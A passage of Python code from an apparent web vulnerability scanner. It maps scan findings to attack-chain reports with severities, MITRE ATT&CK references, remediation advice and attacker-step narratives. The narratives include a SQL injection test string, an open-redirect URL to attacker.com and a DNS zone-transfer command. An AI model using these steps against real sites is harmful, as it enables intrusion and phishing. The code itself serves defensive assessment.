            f"Plain HTTP (no TLS) AND {'/'.join(inj)} vulnerabilities confirmed. "
            "A network attacker intercepts cleartext traffic AND can inject malicious "
            "payloads in-flight — combining passive and active attacks.",
            "MITRE ATT&CK T1557 + T1190",
            "Enforce HTTPS with HSTS (max-age ≥ 31536000). Fix all injection points.",
            inj + ["HTTPS: Not Enabled"], -20,
            ["1. Attacker positions as MitM on same network",
             "2. Intercepts cleartext HTTP traffic (Wireshark / mitmproxy)",
             "3. Injects XSS / SQLi payloads into responses in-flight",
             "4. Steals credentials from intercepted forms"])

    # R29 — API exposure + SQLi
    if ctx["has_api"] and ctx["sqli"]:
        add("API-001",
            "Exposed API Endpoints + SQLi: Automated Data Exfiltration Risk",
            "HIGH",
            "Internal API endpoints are exposed AND SQL injection is confirmed. "
            "APIs accelerate SQLi exploitation — structured JSON responses make "
            "data extraction faster and more precise than HTML scraping.",
            "MITRE ATT&CK T1190, T1048",
            "Enforce API authentication (JWT/OAuth2). Parameterise all DB queries. "
            "Rate-limit API endpoints.",
            [f"API: {p}" for p in ctx["api_paths"][:2]] + _ev_sqli(ctx)[:1], -20,
            ["1. Enumerate API endpoints via /swagger, /openapi.json, or fuzzing",
             "2. Inject SQLi into API parameters (?id=1' OR 1=1--)",
             "3. JSON responses reveal DB schema cleanly",
             "4. Automate extraction with custom script — faster than manual"])

    # R30 — IDOR
    if ctx["idor"]:
        add("IDOR-001",
            "Insecure Direct Object Reference (IDOR): Horizontal Privilege Escalation",
            "HIGH",
            "IDOR vulnerability confirmed. Attacker can access or modify other users' "
            "data by manipulating object identifiers — account IDs, file IDs, order "
            "numbers — without proper authorisation checks.",
            "MITRE ATT&CK T1078, T1212",
            "Implement server-side authorisation checks on every object access. "
            "Use unpredictable identifiers (UUIDs). Log and alert on access anomalies.",
            ["IDOR confirmed via vulnerability scan"], -25,
            ["1. Observe object ID in URL: /api/user/123/profile",
             "2. Change to /api/user/124/profile → another user's data exposed",
             "3. Enumerate all user IDs → mass data exfiltration",
             "4. Modify others' data: change email, address, payment info"])

    # R31 — Open redirect + XSS phishing
    if ctx["open_redirect"] and ctx["xss"]:
        add("REDIR-001",
            "Open Redirect + XSS: Phishing Chain with Trusted Domain",
            "MEDIUM",
            "Open redirect and XSS confirmed. Attacker crafts phishing URLs using "
            "the trusted target domain to redirect victims — bypassing email/browser "
            "safety filters — then executes XSS on landing.",
            "MITRE ATT&CK T1566, T1059.007",
            "Validate redirect destinations against strict allowlist. Fix XSS.",
            _ev_xss(ctx)[:1] + ["Open redirect detected"], -15,
            ["1. Craft: https://victim.com/redirect?url=https://attacker.com",
             "2. Send in phishing email — trusted domain passes spam filters",
             "3. Victim clicks → lands on attacker page or XSS triggers",
             "4. Credential harvesting or session theft"])

    # R32 — Subdomain scope + XSS
    if len(ctx["subdomains"]) > 5 and ctx["xss"]:
        add("STO-001",
            f"Wide Subdomain Scope ({len(ctx['subdomains'])} subdomains) + XSS: Cookie Scope Leakage",
            "MEDIUM",
            f"{len(ctx['subdomains'])} subdomains discovered. XSS on main domain "
            "may steal cookies scoped to *.domain.com, impacting all subdomains. "
            "Risk of subdomain takeover if abandoned subdomains exist.",
            "MITRE ATT&CK T1539",
            "Scope session cookies to exact domain. Set SameSite=Strict. "
            "Audit all subdomains for abandonement and shared session state.",
            [f"{len(ctx['subdomains'])} subdomains found"] + _ev_xss(ctx)[:1], -15,
            ["1. XSS on main.domain.com with Domain=.domain.com cookie scope",
             "2. Cookie readable across all *.domain.com subdomains",
             "3. Identify abandoned subdomain → subdomain takeover",
             "4. Use XSS to exfiltrate session tokens across entire domain scope"])

    # R33 — robots.txt info disclosure
    if ctx["robots_exposes"]:
        add("RECON-001",
            "robots.txt Exposes Sensitive Path Inventory",
            "MEDIUM",
            "robots.txt contains entries for admin, backup, private, or internal paths. "
            "This is a roadmap to the most sensitive parts of the application — "
            "attackers enumerate robots.txt as a first recon step.",
            "OWASP A01:2021 Broken Access Control",
            "Remove sensitive path hints from robots.txt. Access control must be "
            "enforced server-side, not by obscurity.",
            ["robots.txt reveals sensitive paths"], -10,
            ["1. Fetch /robots.txt → reveals /admin, /backup, /internal, /staging",
             "2. Directly navigate to each listed path",
             "3. Access unprotected admin or backup resources"])

    # R34 — Email addresses exposed
    if ctx["has_emails"]:
        add("RECON-002",
            "Email Address Harvesting: Spear-Phishing / Credential Stuffing Risk",
            "MEDIUM",
            f"{len(ctx['email_addrs'])} email address(es) discovered in page source or "
            "metadata. Attackers use harvested emails for targeted spear-phishing, "
            "password reset abuse, and credential stuffing attacks.",
            "MITRE ATT&CK T1589.002, T1566",
            "Remove emails from page source. Use contact forms. "
            "Enable MFA on all discovered accounts.",
            [f"Email: {e}" for e in ctx["email_addrs"][:3]], -10,
            ["1. Harvest emails from page source / metadata / JS files",
             "2. Cross-reference with data breach databases (HaveIBeenPwned)",
             "3. Spear-phish with personalised content",
             "4. Or: credential stuffing with breached passwords"])

    # R35 — Info disclosure in HTML comments
    if ctx["info_in_comments"]:
        add("RECON-003",
            "Sensitive Data in HTML Comments: Developer Info Disclosure",
            "LOW",
            f"{len(ctx['comments'])} HTML comments found. Comments often contain "
            "API endpoints, credentials, debug info, internal hostnames, "
            "or TODO notes that expose application internals.",
            "OWASP A05:2021 Security Misconfiguration",
            "Strip all HTML comments from production builds. "
            "Use build tools (webpack, gulp) to remove comments automatically.",
            [f"{len(ctx['comments'])} HTML comments detected"], -8,
            ["1. View page source → search HTML comments",
             "2. Discover: API keys, internal URLs, DB table names, debug info",
             "3. Use intel to craft targeted attacks"])

    # R36 — JS file exposure → endpoint discovery
    if ctx["has_js"] and ctx["has_api"]:
        add("RECON-004",
            "JavaScript Source + API Exposure: Internal Endpoint Discovery",
            "MEDIUM",
            "JavaScript source files are accessible AND internal API endpoints are exposed. "
            "Attackers analyse JS bundles to discover hidden API routes, authentication "
            "logic, hardcoded keys, and internal service URLs.",
            "MITRE ATT&CK T1213, T1552",
            "Obfuscate production JS. Remove hardcoded secrets from frontend code. "
            "Audit all API endpoints for proper authentication.",
            [f"{len(ctx['js_files'])} JS files accessible"] +
            [f"API: {p}" for p in ctx["api_paths"][:2]], -12,
            ["1. Download main JS bundle from page source",
             "2. Beautify and search for /api, fetch(), axios() calls",
             "3. Discover undocumented endpoints, API keys, JWT secrets",
             "4. Access internal APIs directly"])

    # R37 — DNS zone / DNS port open
    if ctx["dns_open"]:
        add("DNS-001",
            "DNS Service (Port 53) Open: Zone Transfer / Amplification Risk",
            "MEDIUM",
            "DNS port 53 is accessible. Misconfigured DNS servers allow zone transfers "
            "— dumping the entire DNS zone (all subdomains, internal IPs, MX records). "
            "Also exploitable for DNS amplification DDoS attacks.",
            "MITRE ATT&CK T1590.002",
            "Restrict zone transfers to authorised secondary servers. "
            "Implement rate limiting on DNS queries.",
            ["DNS port 53 open"], -10,
            ["1. dig AXFR @target domain.com → attempt full zone transfer",
             "2. If misconfigured: all subdomains + internal IPs exposed",
             "3. Identify dev/staging/internal hosts for further targeting"])

    # R38 — SMTP open → email spoofing
    if ctx["smtp_open"] and not any("spf" in str(h).lower() for h in ctx["sec_headers"]):
        add("SMTP-001",
            "SMTP Open + Missing SPF/DMARC: Email Spoofing Risk",
            "MEDIUM",
            "SMTP port is accessible AND SPF/DMARC headers appear absent. "
            "Attacker can potentially send spoofed emails from this domain, "
            "enabling phishing campaigns that appear to originate from the target.",
            "MITRE ATT&CK T1566.001, T1078",
            "Implement strict SPF, DKIM, and DMARC DNS records. "
            "Block unauthenticated SMTP relay.",
            ["SMTP port open", "SPF/DMARC not detected"], -12,
            ["1. Test open relay: connect to SMTP port directly",
             "2. Craft email with From: ceo@victim.com",
             "3. Missing SPF/DMARC allows delivery to victim employees",
             "4. Spear-phish employees with trusted-looking domain"])

    # ═══════════════════════════════════════════════════════════════════
    # TIER 3 — MEDIUM / CONFIGURATION
    # ═══════════════════════════════════════════════════════════════════

    # R39 — Missing security headers
    if ctx["missing_headers"] >= 4:
        add("CFG-001",
            f"Security Misconfiguration: {ctx['missing_headers']}/7 Security Headers Missing",
            "MEDIUM",
            f"{ctx['missing_headers']} critical HTTP security headers absent. "
            "Expands attack surface for XSS, clickjacking, MIME-sniffing, "
            "and information leakage attacks.",
            "OWASP A05:2021 Security Misconfiguration",
            "Add: CSP, HSTS, X-Frame-Options, X-Content-Type-Options, "
            "Referrer-Policy, Permissions-Policy, X-XSS-Protection.",
            [f"{ctx['missing_headers']} headers missing"], -10,
            ["1. Clickjacking: iframe target site, overlay phishing UI",
             "2. XSS: CSP absent → no restriction on script execution",
             "3. MIME sniffing: browser executes uploaded text file as script"])

    # R40 — No HTTPS (clean, no injections)
    if ctx["no_https"] and not (ctx["xss"] or ctx["sqli"]):
        add("TLS-002",
            "Application Served Over Plain HTTP (No TLS)",
            "MEDIUM",
            "Entire application over unencrypted HTTP. All credentials, session "
            "tokens, and PII transmitted in cleartext — interceptable by any "
            "network observer.",
            "MITRE ATT&CK T1040",
            "Provision TLS certificate (Let's Encrypt is free). "
            "Redirect all HTTP→HTTPS. Enforce HSTS.",
            ["HTTPS: Not Enabled"], -15,
            ["1. Attacker on same network captures HTTP traffic",
             "2. Wireshark / mitmproxy extracts credentials from POST forms",
             "3. Session tokens visible → replay attack for account takeover"])

    # R41 — Exposed services (misc)
    if ctx["exposed_svc_ports"]:
        ports_str = ", ".join(ctx["exposed_svc_ports"][:5])
        add("SVC-001",
            f"Unnecessary Services Exposed: Port(s) {ports_str}",
            "MEDIUM",
            f"Non-essential services on port(s) {ports_str} are internet-facing. "
            "Each open port is an additional attack surface — CVEs, brute force, "
            "and service fingerprinting increase risk.",
            "MITRE ATT&CK T1046, T1190",
            "Close all non-essential ports at firewall. Apply principle of least exposure.",
            [f"Open service port: {p}" for p in ctx["exposed_svc_ports"][:4]], -10,
            ["1. Port scan identifies exposed services",
             "2. Service fingerprinting reveals version info",
             "3. Known CVEs or brute-force against exposed services"])

    # R42 — CVEs only
    if ctx["cve_count"] > 2 and not ctx["sqli"] and not ctx["xss"]:
        add("CVE-002",
            f"{ctx['cve_count']} Known CVEs Detected for Server/Technology Stack",
            "MEDIUM",
            f"{ctx['cve_count']} CVEs associated with detected software. Unpatched CVEs "
            "are exploited by automated scanners within hours of public PoC release.",
            "MITRE ATT&CK T1190",
            "Apply all security patches. Monitor vendor advisories. "
            "Consider WAF virtual patching.",
            [f"Server: {ctx['server']}", f"CVEs: {ctx['cve_count']}"], -10,
            ["1. Detect server version via headers / error pages",
             "2. Cross-reference with CVE / NVD database",
             "3. Download public PoC exploit",
             "4. Execute against unpatched target"])

    # R43 — All clear
    if not chains:
        add("OK-001",
            "No High-Risk Attack Chains Detected",
            "INFO",
            "No high-probability multi-step attack chains identified in this scan. "
            "This does not guarantee absence of vulnerabilities — consider a "
            "manual penetration test for comprehensive coverage.",
            "",
            "Continue regular scanning. Review all MEDIUM/LOW findings. "
            "Schedule periodic manual penetration tests.",
            ["All automated chain rules passed"], 0,
            ["Run a deep scan for broader coverage",
             "Consider manual penetration testing",
             "Review MEDIUM findings for low-hanging fruit"])

    chains.sort(key=lambda c: SEV_ORDER.get(c.severity, 0), reverse=True)
    return chains


# ─────────────────────────────────────────────────────────────────────────────
# PUBLIC API
# ─────────────────────────────────────────────────────────────────────────────
def run_attack_chain_analysis(scan_result: dict,
                               sqli_result: dict = None,
                               xss_result:  dict = None,
                               **kwargs) -> dict:
    ctx    = build_context(scan_result, sqli_result, xss_result)
    chains = _evaluate(ctx)

    crit_n = sum(1 for c in chains if c.severity == "CRITICAL")
    high_n = sum(1 for c in chains if c.severity == "HIGH")
    med_n  = sum(1 for c in chains if c.severity == "MEDIUM")

    vuln_results = ctx["vulns"]
    xss_count  = sum(1 for v in vuln_results if "xss"  in (v.get("vulnerability_type","") or "").lower())
    sqli_count = sum(1 for v in vuln_results if "sql"  in (v.get("vulnerability_type","") or "").lower())
    rce_count  = sum(1 for v in vuln_results if "rce"  in (v.get("vulnerability_type","") or "").lower() or
                                                "command" in (v.get("vulnerability_type","") or "").lower())

    summary = (
        f"{len(chains)} chain(s) detected — "
        f"{crit_n} CRITICAL  {high_n} HIGH  {med_n} MEDIUM"
        + (f"  |  XSS:{xss_count}  SQLi:{sqli_count}" if xss_count or sqli_count else "")
        + (f"  RCE:{rce_count}" if rce_count else "")
    )

    return {
        "chains":         [c.to_dict() for c in chains],
        "total":          len(chains),
        "critical_count": crit_n,
        "high_count":     high_n,
        "medium_count":   med_n,
        "xss_count":      xss_count,
        "sqli_count":     sqli_count,
        "rce_count":      rce_count,
        "summary":        summary,
    }


# backwards-compat alias
def aggregate_scan_context(scan_result, sqli_result=None, xss_result=None, **kw):
    return build_context(scan_result, sqli_result, xss_result)
